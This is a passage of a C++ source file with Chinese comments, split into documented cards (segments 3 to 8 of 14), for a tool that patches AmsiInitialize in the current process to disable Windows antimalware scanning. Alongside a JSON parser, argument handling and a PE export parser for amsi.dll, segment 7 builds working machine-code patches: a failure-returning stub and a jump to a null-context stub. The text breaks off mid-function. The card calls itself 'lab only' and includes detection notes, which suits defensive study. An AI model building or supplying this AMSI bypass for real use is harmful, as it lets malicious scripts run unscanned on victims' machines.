条件：见卡头前提；本段另需 `stderr` 可写；`emitLog` 写失败不改变退出码与流程；日志不含凭据、载荷内容或真实主机信息，`toWide` 依赖系统 ANSI 代码页。
检测/噪声：无独立行为，随主流程（配置校验、补丁写入与探针）触发；日志为本程序自产记录而非系统遥测，重定向到文件时由调用方 shell 创建与写入。

### 3. UTF-8 校验与 MiniJson 字符串词法

本段提供 `validUtf8` 与 `MiniJson` 的词法部分：`ws` 跳过 JSON 空白，`lit` 匹配字面量，`hex4` 读取 `\uXXXX`，`appendUtf8` 编码补充平面码点，`parseString` 解码字符串转义并拒绝孤立代理与控制字符。`ConfigFields` 存放顶层三个已知字段；失败由 `loadConfigLayer` 归类 `E_JSON`。

```cpp
// AmsiInitialize返回失败补丁.cpp 第 3/14 段：UTF-8 校验与 MiniJson 字符串词法
// validUtf8：按 RFC 3629 校验字节串；截断序列、非法续字节、过长编码、越 U+10FFFF 或代理区码点返回 false。
bool validUtf8(const std::string& s) {
    size_t i = 0;
    // 逐码点扫描，i 指向当前码点起始字节
    while (i < s.size()) {
        // 按无符号字节读取首字节，避免高位字节被当作负 char
        unsigned char c = static_cast<unsigned char>(s[i]);
        if (c < 0x80) { ++i; continue; }
        // 按首字节高位前缀确定 2/3/4 字节长度，其它首字节模式非法
        size_t n = (c & 0xE0) == 0xC0 ? 2 : (c & 0xF0) == 0xE0 ? 3 : (c & 0xF8) == 0xF0 ? 4 : 0;
        if (!n || i + n > s.size()) return false;
        // 取首字节低位有效位作为码点初值，再逐续字节拼接
        unsigned int cp = c & (0x7Fu >> n);
        for (size_t k = 1; k < n; ++k) {
            unsigned char d = static_cast<unsigned char>(s[i + k]);
            if ((d & 0xC0) != 0x80) return false;
            cp = (cp << 6) | (d & 0x3Fu);
        }
        // 拒绝过长编码、超过 U+10FFFF 以及 UTF-16 代理区码点
        if ((n == 2 && cp < 0x80) || (n == 3 && cp < 0x800) || (n == 4 && cp < 0x10000) ||
            cp > 0x10FFFF || (cp >= 0xD800 && cp <= 0xDFFF)) return false;
        i += n;
    }
    return true;
}
// ConfigFields：JSON 配置层提取出的三个已知字段及其出现/类型标记；badType 为 true 时归 E_VERIFY。
struct ConfigFields {
    bool hasLogLevel = false, hasAppName = false, hasPatchMode = false, badType = false;
    std::string logLevel, appName, patchMode;
};
// MiniJson：仅用标准库的严格 JSON 解析器（RFC 8259 子集），只读取顶层三个字符串字段；
// 拒绝重复键、尾随内容、非法转义与超过 64 层嵌套；非字符串已知字段置 badType 而不立即失败。
struct MiniJson {
    const std::string& s;
    size_t p = 0;
    int depth = 0;
    ConfigFields f;
    explicit MiniJson(const std::string& text) : s(text) {}
    // ws：跳过 JSON 允许的空格、制表、回车与换行；不越过字符串内部字符。
    void ws() { while (p < s.size() && std::isspace(static_cast<unsigned char>(s[p]))) ++p; }
    // lit：在游标处匹配 true/false/null 字面量；成功时前移并返回 true，失败不动游标。
    bool lit(const char* v) {
        size_t n = std::strlen(v);
        if (s.compare(p, n, v) != 0) return false;
        p += n;
        return true;
    }
    // hex4：读取 4 位大小写十六进制码元；不足或遇非十六进制字符返回 false，调用方据此终止解析。
    bool hex4(unsigned int& out) {
        if (p + 4 > s.size()) return false;
        out = 0;
        for (int k = 0; k < 4; ++k) {
            char c = s[p++];
            int d = (c >= '0' && c <= '9') ? c - '0' : (c >= 'a' && c <= 'f') ? c - 'a' + 10 :
                    (c >= 'A' && c <= 'F') ? c - 'A' + 10 : -1;
            if (d < 0) return false;
            out = (out << 4) | static_cast<unsigned int>(d);
        }
        return true;
    }
    // appendUtf8：把非代理码点编码为 1–4 字节 UTF-8 追加到 out；调用方已排除代理项与越界值。
    static void appendUtf8(std::string& out, unsigned int cp) {
        unsigned int n = cp <= 0x7F ? 1 : cp <= 0x7FF ? 2 : cp <= 0xFFFF ? 3 : 4;
        for (unsigned int k = 1; k < n; ++k)
            out += static_cast<char>(0x80 | ((cp >> (6 * (n - 1 - k))) & 0x3F));
        unsigned int lead = n == 1 ? 0 : (0xFFu << (8 - n)) & 0xFFu;
        out += static_cast<char>(lead | (cp >> (6 * (n - 1))));
    }
    // parseString：解析双引号字符串并解码转义写入 out；未闭合、原始控制字符、非法转义或孤立代理返回 false。
    bool parseString(std::string& out) {
        if (p >= s.size() || s[p] != '"') return false;
        ++p; out.clear();
        while (p < s.size()) {
            // 读取下一字节；未转义字节直接追加（含 UTF-8 多字节）
            unsigned char c = static_cast<unsigned char>(s[p++]);
            if (c == '"') return true;
            if (c < 0x20) return false;
            if (c != '\\') { out += static_cast<char>(c); continue; }
            // 反斜杠后必须是受支持的转义类型
            if (p >= s.size()) return false;
            char e = s[p++];
            if (e == '"' || e == '\\' || e == '/') out += e;
            else if (e == 'b') out += '\b';
            else if (e == 'f') out += '\f';
            else if (e == 'n') out += '\n';
            else if (e == 'r') out += '\r';
            else if (e == 't') out += '\t';
            else if (e == 'u') {
                // 解析 \uXXXX；高代理必须配对低代理后合并为补充平面码点，孤立代理直接拒绝
                unsigned int cp = 0;
                if (!hex4(cp)) return false;
                if (cp >= 0xD800 && cp <= 0xDBFF) {
                    if (p + 2 > s.size() || s[p] != '\\' || s[p + 1] != 'u') return false;
                    p += 2;
                    unsigned int lo = 0;
                    if (!hex4(lo) || lo < 0xDC00 || lo > 0xDFFF) return false;
                    cp = 0x10000 + ((cp - 0xD800) << 10) + (lo - 0xDC00);
                } else if (cp >= 0xDC00 && cp <= 0xDFFF) {
                    return false;
                }
                appendUtf8(out, cp);
            } else return false;
        }
        return false;
    }
```
条件：见卡头前提；本段为纯内存字节与字符串校验，输入由 `loadConfigLayer` 限制在 1 MiB 并先排除 UTF-8 BOM。
检测/噪声：无独立行为，随主流程（配置合并）触发；不产生文件、进程或内存保护事件。

### 4. MiniJson 数值与对象解析

本段补齐 `MiniJson` 的数值词法与递归下降解析：`digits`/`parseNumber` 按 RFC 8259 校验数字（禁止前导零），`parseValue` 处理对象、数组、字符串、字面量与数字，在顶层对象拒绝重复键并提取 `log_level`、`app_name`、`patch_mode`，其余字段只做语法校验；`parse` 要求消费完整文本、拒绝尾随内容。

```cpp
// AmsiInitialize返回失败补丁.cpp 第 4/14 段：MiniJson 数值与对象解析
// digits：消费至少一位十进制数字；无数字返回 false。
bool digits() {
    if (p >= s.size() || !std::isdigit(static_cast<unsigned char>(s[p]))) return false;
    while (p < s.size() && std::isdigit(static_cast<unsigned char>(s[p]))) ++p;
    return true;
}
// parseNumber：按 RFC 8259 校验负号、整数、小数与指数；禁止前导零，不转换数值。
bool parseNumber() {
    if (p < s.size() && s[p] == '-') ++p;
    if (p < s.size() && s[p] == '0') ++p;
    else if (!digits()) return false;
    // 可选小数部分：小数点后至少一位数字
    if (p < s.size() && s[p] == '.') { ++p; if (!digits()) return false; }
    // 可选指数部分：e/E 后可带正负号，再接至少一位数字
    if (p < s.size() && (s[p] == 'e' || s[p] == 'E')) {
        ++p;
        if (p < s.size() && (s[p] == '+' || s[p] == '-')) ++p;
        if (!digits()) return false;
    }
    return true;
}
// parseValue：解析任意 JSON 值；顶层对象拒绝重复键并提取 log_level/app_name/patch_mode 字符串。
bool parseValue() {
    // 嵌套深度计数超过 64 即拒绝，避免深嵌套耗尽栈
    if (++depth > 64) return false;
    ws();
    if (p >= s.size()) return false;
    char c = s[p];
    bool ok = false;
    if (c == '{') {
        // 对象：局部 keys 表检测重复键；顶层已知字段要求字符串，其余字段按通用值校验
        ++p; ws();
        std::vector<std::string> keys;
        if (p < s.size() && s[p] == '}') { ++p; ok = true; }
        else for (;;) {
            ws();
            std::string key;
            if (!parseString(key)) return false;
            for (const auto& seen : keys) if (seen == key) return false;
            keys.push_back(key);
            ws();
            if (p >= s.size() || s[p++] != ':') return false;
            ws();
            // 已知字段且下一个字符为引号：解析字符串并写入 ConfigFields；否则标记类型错误后仍做语法校验
            bool known = depth == 1 && (key == "log_level" || key == "app_name" || key == "patch_mode");
            if (known && p < s.size() && s[p] == '"') {
                std::string val;
                if (!parseString(val)) return false;
                if (key == "log_level") { f.hasLogLevel = true; f.logLevel = val; }
                else if (key == "app_name") { f.hasAppName = true; f.appName = val; }
                else { f.hasPatchMode = true; f.patchMode = val; }
            } else {
                if (known) f.badType = true;
                if (!parseValue()) return false;
            }
            ws();
            if (p >= s.size()) return false;
            if (s[p] == ',') { ++p; continue; }
            if (s[p] == '}') { ++p; ok = true; break; }
            return false;
        }
    } else if (c == '[') {
        // 数组：只校验元素语法；本卡配置不使用数组字段，允许出现但不读取
        ++p; ws();
        if (p < s.size() && s[p] == ']') { ++p; ok = true; }
        else for (;;) {
            if (!parseValue()) return false;
            ws();
            if (p >= s.size()) return false;
            if (s[p] == ',') { ++p; continue; }
            if (s[p] == ']') { ++p; ok = true; break; }
            return false;
        }
    } else if (c == '"') {
        // 顶层或对象之外的字符串值：只校验转义，不保存内容
        std::string tmp;
        ok = parseString(tmp);
    } else if (c == 't') ok = lit("true");
    else if (c == 'f') ok = lit("false");
    else if (c == 'n') ok = lit("null");
    else ok = parseNumber();
    --depth;
    return ok;
}
// parse：从游标 0 解析一个值并要求其后仅剩空白；空输入、尾随内容或语法错误返回 false。
bool parse() {
    if (!parseValue()) return false;
    ws();
    return p == s.size();
}
};
```
条件：见卡头前提；本段只处理已由 `loadConfigLayer` 读入内存并通过 UTF-8 校验的配置文本，输入上限 1 MiB。
检测/噪声：无独立行为，随主流程（配置合并）触发；不产生文件、进程或内存保护事件。

### 5. 选项结构、用法与命令行解析

本段定义运行选项 `Options` 与 `parseArgs`：`Options` 保存三个可配置字段的默认值与命令行显式值，并用 `cli*` 标志记录命令行是否显式给出，供后续四层合并判定优先级；`parseArgs` 逐项识别本卡选项，未知参数或缺值以 `E_ARG` 抛出，`--help` 仅置位而不提前读取配置。

```cpp
// AmsiInitialize返回失败补丁.cpp 第 5/14 段：选项结构、用法与命令行解析
// Options：运行选项与命令行开关；logLevel/appName/patchMode 先存命令行显式值，
// 随后由 resolveOptions 按四层优先级覆盖为最终值；cli* 标志记录命令行是否显式给出该字段。
struct Options {
    std::string logLevel = CSKF_LOG_LEVEL_DEFAULT;
    std::string appName = CSKF_APP_NAME_DEFAULT;
    std::string patchMode = CSKF_PATCH_MODE_DEFAULT;
    std::string backupFile = "./amsi_init_backup.txt";
    std::string configPath;
    bool help = false, selftest = false, restore = false, loadAmsi = false, probe = true, forceCallChain = false;
    bool cliLogLevel = false, cliAppName = false, cliPatchMode = false;
    bool explicitConfig = false;
};
// printUsage：打印用法与隔离靶场提示到 stdout；不读取配置、不加载模块、不改内存。
void printUsage() {
    std::printf(
        "usage: AmsiInitialize返回失败补丁 [--config <file>] [--log-level <DEBUG|INFO|WARN|ERROR>]\n"
        "       [--app-name <name>] [--patch-mode <fail|null-context>] [--backup <file>]\n"
        "       [--load] [--probe|--no-probe] [--force-call-chain] [--restore] [--selftest] [--help]\n"
        "lab only: patches AmsiInitialize inside the current process; never targets other processes\n");
}
// parseArgs：逐项解析命令行；未知参数、缺值或多余参数抛 PatchError(1,E_ARG)。
// --help 只置位，由 run 在合并配置前直接打印用法退出 0。
void parseArgs(int argc, char** argv, Options& opt) {
    for (int i = 1; i < argc; ++i) {
        std::string a = argv[i];
        // 无值开关：只需置位，不消耗后续参数
        if (a == "--help") { opt.help = true; continue; }
        if (a == "--selftest") { opt.selftest = true; continue; }
        if (a == "--restore") { opt.restore = true; continue; }
        if (a == "--load") { opt.loadAmsi = true; continue; }
        if (a == "--probe") { opt.probe = true; continue; }
        if (a == "--no-probe") { opt.probe = false; continue; }
        if (a == "--force-call-chain") { opt.forceCallChain = true; continue; }
        // 带值开关：缺少下一个参数立即报 E_ARG，避免使用错位值
        auto need = [&](const char* name) -> std::string {
            if (i + 1 >= argc) throw PatchError(1, "E_ARG", std::string("missing value for ") + name);
            return argv[++i];
        };
        if (a == "--config") { opt.configPath = need("--config"); opt.explicitConfig = true; }
        else if (a == "--log-level") { opt.logLevel = need("--log-level"); opt.cliLogLevel = true; }
        else if (a == "--app-name") { opt.appName = need("--app-name"); opt.cliAppName = true; }
        else if (a == "--patch-mode") { opt.patchMode = need("--patch-mode"); opt.cliPatchMode = true; }
        else if (a == "--backup") { opt.backupFile = need("--backup"); }
        else throw PatchError(1, "E_ARG", "unknown argument: " + a);
    }
}
```
条件：见卡头前提；仅解析本进程参数，不访问文件、模块或内存；同名字段在命令行重复出现时后出现者覆盖前者。
检测/噪声：无独立行为，随主流程（配置合并）触发；参数解析本身不产生系统遥测，日志在 `fatal` 时记录 `E_ARG` 原因。

### 6. 配置读取、四层合并与选项校验

本段实现配置路径解析与四层合并：`validMode`/`validAppName` 校验占位符格式，`readFileCapped` 以宽字符路径只读打开并限制大小，`loadConfigLayer` 负责默认路径跳过、显式路径缺失、BOM/UTF-8/严格 JSON 与字段类型检查，`pickValue` 按「命令行 > 环境变量 > JSON > 编译宏」取值，`resolveOptions` 应用日志阈值后校验最终配置。所有失败按 D02 退出码抛出，不触碰 `amsi.dll`。

```cpp
// AmsiInitialize返回失败补丁.cpp 第 6/14 段：配置读取、四层合并与选项校验
// validMode：仅接受 fail 与 null-context 两种方案名；空串或其它值返回 false。
bool validMode(const std::string& m) { return m == "fail" || m == "null-context"; }
// validAppName：1–128 字符，仅允许 ASCII 字母、数字、点、下划线、连字符；避免控制字符与不可转换文本。
bool validAppName(const std::string& s) {
    if (s.empty() || s.size() > 128) return false;
    for (unsigned char c : s) {
        bool ok = (c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9') ||
                  c == '.' || c == '_' || c == '-';
        if (!ok) return false;
    }
    return true;
}
// readFileCapped：以宽字符路径只读打开文件并读取至多 cap 字节；超限置 tooBig=true；
// 失败返回 false 并在 err 写 GetLastError() 值，调用方按场景归类 E_ARG/E_JSON/E_PERM/E_INTERNAL。
bool readFileCapped(const std::wstring& path, DWORD cap, std::vector<uint8_t>& out, DWORD& err, bool& tooBig) {
    err = 0; tooBig = false;
    HANDLE h = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) { err = GetLastError(); return false; }
    // 先取文件大小并限制上限，防止读取超大文件耗尽内存
    LARGE_INTEGER sz{};
    if (!GetFileSizeEx(h, &sz)) { err = GetLastError(); CloseHandle(h); return false; }
    if (sz.QuadPart < 0 || sz.QuadPart > static_cast<LONGLONG>(cap)) { tooBig = true; CloseHandle(h); return false; }
    out.resize(static_cast<size_t>(sz.QuadPart));
    // 循环读取直到填满文件大小；意外 EOF 视为读失败
    DWORD total = 0;
    while (total < out.size()) {
        DWORD chunk = 0;
        if (!ReadFile(h, out.data() + total, static_cast<DWORD>(out.size() - total), &chunk, nullptr)) {
            err = GetLastError(); CloseHandle(h); out.clear(); return false;
        }
        if (chunk == 0) break;
        total += chunk;
    }
    CloseHandle(h);
    if (total != out.size()) { err = ERROR_HANDLE_EOF; return false; }
    return true;
}
// loadConfigLayer：解析配置路径并读取 JSON 层；默认路径不存在时跳过；显式路径不存在退出 1（E_ARG）；
// 读取被拒退出 4（E_PERM）；过大、BOM、非 UTF-8、语法错误、重复键、尾随内容退出 3（E_JSON）；
// 已知字段非字符串退出 3（E_VERIFY）。成功返回 ConfigFields，缺失字段保持 has*=false。
ConfigFields loadConfigLayer(const Options& opt) {
    std::string cfgPath = "./cskf.json";
    bool explicitPath = false;
    // 路径优先级：命令行 --config > 环境变量 CSKF_CONFIG > 默认 ./cskf.json
    if (opt.explicitConfig) { cfgPath = opt.configPath; explicitPath = true; }
    else if (const char* e = std::getenv("CSKF_CONFIG"); e && *e) { cfgPath = e; explicitPath = true; }
    if (cfgPath.empty() || cfgPath.size() > 260)
        throw PatchError(1, "E_ARG", "config path empty or longer than 260 chars");
    std::wstring wpath = toWide(cfgPath.c_str());
    if (wpath.empty()) throw PatchError(1, "E_ARG", "config path is not valid ANSI text");
    std::vector<uint8_t> bytes;
    DWORD err = 0; bool tooBig = false;
    if (!readFileCapped(wpath, kMaxCfgBytes, bytes, err, tooBig)) {
        if (tooBig) throw PatchError(3, "E_JSON", "config exceeds 1 MiB");
        if (err == ERROR_FILE_NOT_FOUND || err == ERROR_PATH_NOT_FOUND) {
            // 显式指定的配置缺失是参数错误；默认配置缺失则跳过文件层继续
            if (explicitPath) throw PatchError(1, "E_ARG", "config file not found: " + winErr(err));
            return ConfigFields{};
        }
        if (err == ERROR_ACCESS_DENIED) throw PatchError(4, "E_PERM", "config access denied: " + winErr(err));
        if (explicitPath) throw PatchError(1, "E_ARG", "config unreadable: " + winErr(err));
        return ConfigFields{};
    }
    // 拒绝 UTF-8 BOM 与非 UTF-8 字节；JSON 不允许 BOM 与非法编码
    if (bytes.size() >= 3 && bytes[0] == 0xEF && bytes[1] == 0xBB && bytes[2] == 0xBF)
        throw PatchError(3, "E_JSON", "config has UTF-8 BOM");
    std::string text(bytes.begin(), bytes.end());
    if (!validUtf8(text)) throw PatchError(3, "E_JSON", "config is not valid UTF-8");
    // 严格解析顶层对象；语法错误、重复键、空文件与尾随内容统一归 E_JSON
    MiniJson parser(text);
    if (!parser.parse()) throw PatchError(3, "E_JSON", "config JSON syntax error or trailing content");
    if (parser.f.badType) throw PatchError(3, "E_VERIFY", "config known field is not a string");
    return parser.f;
}
// pickValue：按 D02 四层优先级取值：命令行显式值 > CSKF_* 环境变量（非空） > JSON 字段 > 编译期默认宏。
std::string pickValue(bool cliSet, const std::string& cliVal, const char* envName,
                      bool hasJson, const std::string& jsonVal, const char* macroDefault) {
    if (cliSet) return cliVal;
    const char* e = std::getenv(envName);
    if (e && *e) return e;
    if (hasJson) return jsonVal;
    return macroDefault;
}
// resolveOptions：合并最终配置并校验；先应用日志阈值，再校验模式、应用名与备份路径；不访问模块与内存。
void resolveOptions(Options& opt) {
    if (opt.help) return;  // --help 不读取配置文件
    ConfigFields cfg = loadConfigLayer(opt);
    // 三个可配置字段按四层优先级合并
    opt.logLevel = pickValue(opt.cliLogLevel, opt.logLevel, "CSKF_LOG_LEVEL", cfg.hasLogLevel, cfg.logLevel, CSKF_LOG_LEVEL_DEFAULT);
    opt.appName = pickValue(opt.cliAppName, opt.appName, "CSKF_APP_NAME", cfg.hasAppName, cfg.appName, CSKF_APP_NAME_DEFAULT);
    opt.patchMode = pickValue(opt.cliPatchMode, opt.patchMode, "CSKF_PATCH_MODE", cfg.hasPatchMode, cfg.patchMode, CSKF_PATCH_MODE_DEFAULT);
    // 先确定日志阈值，使后续校验与运行日志按最终级别过滤
    int lvl = levelOf(opt.logLevel.c_str());
    if (lvl < 0) throw PatchError(1, "E_ARG", "log_level must be DEBUG/INFO/WARN/ERROR");
    g_logLevel = lvl;
    // 校验模式枚举、应用名格式与备份路径长度（只校验不创建文件）
    if (!validMode(opt.patchMode)) throw PatchError(1, "E_ARG", "patch_mode must be fail or null-context");
    if (!validAppName(opt.appName)) throw PatchError(1, "E_ARG", "app_name must be 1..128 chars of [A-Za-z0-9._-]");
    if (opt.backupFile.empty() || opt.backupFile.size() > 260)
        throw PatchError(1, "E_ARG", "backup path empty or longer than 260 chars");
}
```
条件：见卡头前提；只读取指定 JSON 配置文件（可选）与环境变量；不写文件、不加载 `amsi.dll`、不分配内存；`<PATCH_MODE>`、`<APP_NAME>` 的取值为占位符注入结果。
检测/噪声：无独立行为，随主流程（模块定位与补丁写入）触发；配置读取本身不产生目标侧改动，`fatal` 日志只记错误原因，不回显配置原文。

### 7. 补丁字节、自写桩、跳转指令与备份文本

本段集中定义两种补丁的机器码与备份文本格式：`buildFailPatch` 从 `kFailHr` 小端生成 6 字节 `mov eax,imm32; ret`；`buildNullCtxStub` 返回 15 字节 `test/jz/mov/xor/ret` 桩，先判断 `RDX` 非空再把 `*amsiContext` 置零并返回 `S_OK`；`buildJumpPatch` 生成 12 字节绝对间接跳转；`isFailPatch`/`isJumpPatch`/`isKnownPatch` 用于幂等与 `--restore` 的入口识别，`buildBackupText`/`parseBackupText` 负责 16 字节原字节备份文本的编码与校验。

```cpp
// AmsiInitialize返回失败补丁.cpp 第 7/14 段：补丁字节、自写桩、跳转指令与备份文本
// buildFailPatch：返回方案 A 的 6 字节桩 B8 <kFailHr 小端> C3；由常量派生字节，避免硬编码与常量不一致。
std::vector<uint8_t> buildFailPatch() {
    std::vector<uint8_t> p;
    p.push_back(0xB8);  // mov eax, imm32
    for (int i = 0; i < 4; ++i) p.push_back(static_cast<uint8_t>((kFailHr >> (8 * i)) & 0xFF));
    p.push_back(0xC3);  // ret（x64 由调用方清栈，无需 ret imm16）
    return p;
}
// buildNullCtxStub：返回方案 B 的 15 字节桩，x64 下 RDX 是第二个参数 *amsiContext。
// 字节布局：test rdx,rdx（3）；jz +7（2）；mov qword [rdx],0（7）；xor eax,eax（2）；ret（1）。
std::vector<uint8_t> buildNullCtxStub() {
    return {0x48, 0x85, 0xD2,                    // test rdx, rdx：检查输出上下文指针是否为空
            0x74, 0x07,                          // jz +7：空指针时跳过 7 字节写入，直接返回 S_OK
            0x48, 0xC7, 0x02, 0x00, 0x00, 0x00, 0x00,  // mov qword ptr [rdx], 0：先把 *amsiContext 置空
            0x31, 0xC0,                          // xor eax, eax：返回值 S_OK
            0xC3};                               // ret：返回调用方
}
// buildJumpPatch：生成 12 字节入口跳转 48 B8 <桩地址小端 8 字节> FF E0（mov rax,imm64; jmp rax）；
// 不改写其他参数寄存器，仅覆盖 RAX（函数入口允许易失），不依赖相对位移。
std::vector<uint8_t> buildJumpPatch(uint64_t target) {
    std::vector<uint8_t> p = {0x48, 0xB8};
    for (int i = 0; i < 8; ++i) p.push_back(static_cast<uint8_t>((target >> (8 * i)) & 0xFF));
    p.push_back(0xFF);  // FF E0 = jmp rax
    p.push_back(0xE0);
    return p;
}
// isFailPatch：判断入口前 6 字节是否等于方案 A 桩；用于 `--restore` 识别已知补丁与幂等检查。
bool isFailPatch(const std::vector<uint8_t>& b) {
    if (b.size() < kFailLen) return false;
    std::vector<uint8_t> f = buildFailPatch();
    return std::equal(f.begin(), f.end(), b.begin());
}
// isJumpPatch：判断入口前 12 字节是否符合 mov rax,imm64; jmp rax 跳转形态（不校验目标页属性）。
bool isJumpPatch(const std::vector<uint8_t>& b) {
    return b.size() >= kJumpLen && b[0] == 0x48 && b[1] == 0xB8 && b[10] == 0xFF && b[11] == 0xE0;
}
// isKnownPatch：两种本卡补丁形态之一即视为已知；`--restore` 只恢复已知形态，避免覆盖其它产品钩子。
bool isKnownPatch(const std::vector<uint8_t>& b) { return isFailPatch(b) || isJumpPatch(b); }
// patchLenForMode：按方案名返回补丁覆盖字节数，配置校验后仅取 fail 或 null-context。
DWORD patchLenForMode(const std::string& mode) { return mode == "null-context" ? kJumpLen : kFailLen; }
// buildBackupText：把入口原 16 字节编码为 orig_hex=<hex> 单行文本，供备份文件写入与后续 `--restore` 读取。
std::string buildBackupText(const std::vector<uint8_t>& orig) {
    return "orig_hex=" + hexEncode(orig) + "\n";
}
// parseBackupText：从备份文本中查找 orig_hex= 行并解码为恰好 16 字节；缺失、格式或长度不符返回 false。
bool parseBackupText(const std::string& text, std::vector<uint8_t>& orig) {
    const std::string key = "orig_hex=";
    size_t pos = text.find(key);
    if (pos == std::string::npos) return false;
    size_t start = pos + key.size();
    size_t end = text.find_first_of("\r\n", start);
    std::string hex = text.substr(start, end == std::string::npos ? std::string::npos : end - start);
    return hexDecode(hex, kOrigLen, orig);
}
```
条件：见卡头前提；本段为纯内存字节构造与文本解析，不调用系统 API、不分配内存；跳转目标在运行时才确定为自写桩地址，自检时用占位地址生成模板。
检测/噪声：无独立行为，随主流程（补丁应用与 `--restore` 识别）触发；代码中的字节序列本身是本卡补丁特征，检测规则可按导出入口字节匹配。

### 8. 磁盘 PE 导出解析与备份文件读写

本段实现两项文件相关能力：`peFindExportFileOffset` 解析磁盘 System32 `amsi.dll` 的 PE32+ 头、节表与导出目录，按名称 `AmsiInitialize` 找到入口文件偏移，用于 `--restore` 在备份缺失时重算原 16 字节；`readDiskExportEntry` 读取该偏移处字节；`writeBackupFile`/`readBackupFile` 负责备份文件的创建、读取与错误码区分。所有表索引都做范围检查，异常输入返回 `E_VERIFY` 或对应 I/O 错误而不崩溃。

```cpp
// AmsiInitialize返回失败补丁.cpp 第 8/14 段：磁盘 PE 导出解析与备份文件读写
// rd16 / rd32：从字节缓冲区按小端读取 16/32 位整数；调用前必须已确认 off+2 或 off+4 不越界。
uint16_t rd16(const std::vector<uint8_t>& b, size_t off) {
    return static_cast<uint16_t>(b[off] | (static_cast<uint16_t>(b[off + 1]) << 8));
}
uint32_t rd32(const std::vector<uint8_t>& b, size_t off) {
    return static_cast<uint32_t>(b[off]) | (static_cast<uint32_t>(b[off + 1]) << 8) |
           (static_cast<uint32_t>(b[off + 2]) << 16) | (static_cast<uint32_t>(b[off + 3]) << 24);
}
// peFindExportFileOffset：在 PE32+ 映像内按导出名查函数 RVA 并换算为文件偏移；
// 校验 DOS/NT 头、可选头 magic、导出目录与节表边界；失败返回 false 并在 why 写原因。
bool peFindExportFileOffset(const std::vector<uint8_t>& pe, const char* name, DWORD& fileOff, std::string& why) {
    // 1) 校验 MZ 头与 e_lfanew 处的 PE\0\0 签名
    if (pe.size() < 0x40 || pe[0] != 'M' || pe[1] != 'Z') { why = "disk image is not MZ"; return false; }
    DWORD peOff = rd32(pe, 0x3C);
    if (peOff > pe.size() || pe.size() - peOff < 24) { why = "PE header out of range"; return false; }
    if (pe[peOff] != 'P' || pe[peOff + 1] != 'E' || pe[peOff + 2] != 0 || pe[peOff + 3] != 0) {
        why = "PE signature missing"; return false;
    }
    WORD numSec = rd16(pe, peOff + 6);
    WORD optSize = rd16(pe, peOff + 20);
    size_t optOff = static_cast<size_t>(peOff) + 24;
    if (optSize < 112 || optOff + optSize > pe.size()) { why = "optional header truncated"; return false; }
    // 2) 仅接受 PE32+（magic 0x20B），读取 DataDirectory[0] 的导出目录 RVA 与大小
    if (rd16(pe, optOff) != 0x20B) { why = "disk image is not PE32+"; return false; }
    DWORD expRva = rd32(pe, optOff + 112), expSize = rd32(pe, optOff + 116);
    if (expRva == 0 || expSize == 0) { why = "export directory absent"; return false; }
    // 3) RVA 到文件偏移：遍历节表，仅节原始数据范围内可映射
    auto rvaToOff = [&](DWORD rva, DWORD& off) -> bool {
        size_t secBase = optOff + optSize;
        for (WORD i = 0; i < numSec; ++i) {
            size_t so = secBase + static_cast<size_t>(i) * 40;
            if (so + 40 > pe.size()) return false;
            DWORD vsize = rd32(pe, so + 8), va = rd32(pe, so + 12);
            DWORD rsize = rd32(pe, so + 16), rptr = rd32(pe, so + 20);
            DWORD span = std::max(vsize, rsize);
            if (rva >= va && rva - va < span) {
                DWORD delta = rva - va;
                if (delta >= rsize) return false;  // 落在未初始化区，磁盘无对应字节
                off = rptr + delta;
                return off < pe.size();
            }
        }
        return false;
    };
    // 4) 映射导出目录并读取名称数、函数表、名称表、序号表 RVA
    DWORD expOff = 0;
    if (!rvaToOff(expRva, expOff) || expOff + 40 > pe.size()) { why = "export directory unmapped"; return false; }
    DWORD numNames = rd32(pe, expOff + 24);
    DWORD funcsRva = rd32(pe, expOff + 28), namesRva = rd32(pe, expOff + 32), ordsRva = rd32(pe, expOff + 36);
    if (numNames == 0 || numNames > 65536) { why = "export name count invalid"; return false; }
    DWORD funcsOff = 0, namesOff = 0, ordsOff = 0;
    if (!rvaToOff(funcsRva, funcsOff) || !rvaToOff(namesRva, namesOff) || !rvaToOff(ordsRva, ordsOff)) {
        why = "export tables unmapped"; return false;
    }
    if (namesOff + static_cast<size_t>(numNames) * 4 > pe.size() ||
        ordsOff + static_cast<size_t>(numNames) * 2 > pe.size()) { why = "export tables truncated"; return false; }
    // 5) 逐个名称比对（含结尾 NUL）；命中后按序号取函数 RVA 并换算文件偏移
    size_t nameLen = std::strlen(name);
    for (DWORD i = 0; i < numNames; ++i) {
        DWORD nameRva = rd32(pe, namesOff + static_cast<size_t>(i) * 4);
        DWORD nameOff = 0;
        if (!rvaToOff(nameRva, nameOff)) continue;
        if (nameOff + nameLen + 1 > pe.size()) continue;
        if (std::strncmp(reinterpret_cast<const char*>(pe.data() + nameOff), name, nameLen + 1) != 0) continue;
        WORD ord = rd16(pe, ordsOff + static_cast<size_t>(i) * 2);
        if (static_cast<size_t>(funcsOff) + (static_cast<size_t>(ord) + 1) * 4 > pe.size()) {
            why = "export function table out of range"; return false;
        }
        DWORD funcRva = rd32(pe, funcsOff + static_cast<size_t>(ord) * 4);
        DWORD funcOff = 0;
        if (!rvaToOff(funcRva, funcOff)) { why = "export function RVA unmapped"; return false; }
        fileOff = funcOff;
        return true;
    }
    why = std::string("export not found: ") + name;
    return false;
}
// readDiskExportEntry：读取磁盘 amsi.dll 至上限 16 MiB，定位指定导出入口并复制 len 字节原字节；
// 失败时填写 err（文件 I/O）与 why（解析原因），不抛异常。
bool readDiskExportEntry(const std::wstring& path, const char* name, DWORD len,
                         std::vector<uint8_t>& out, DWORD& err, std::string& why) {
    std::vector<uint8_t> pe;
    bool tooBig = false;
    if (!readFileCapped(path, kMaxPeBytes, pe, err, tooBig)) {
        why = tooBig ? "amsi.dll exceeds 16 MiB" : "open/read amsi.dll failed: " + winErr(err);
        return false;
    }
    DWORD off = 0;
    if (!peFindExportFileOffset(pe, name, off, why)) return false;
    if (off + len > pe.size()) { why = "export entry beyond file size"; return false; }
    out.assign(pe.begin() + off, pe.begin() + off + len);
    return true;
}
// writeBackupFile：在修改内存前把备份文本写入指定文件（CREATE_ALWAYS 覆盖）；权限被拒返回 err=5，调用方归 E_PERM。
bool writeBackupFile(const std::string& path, const std::string& text, DWORD& err, std::string& why) {
    err = 0;
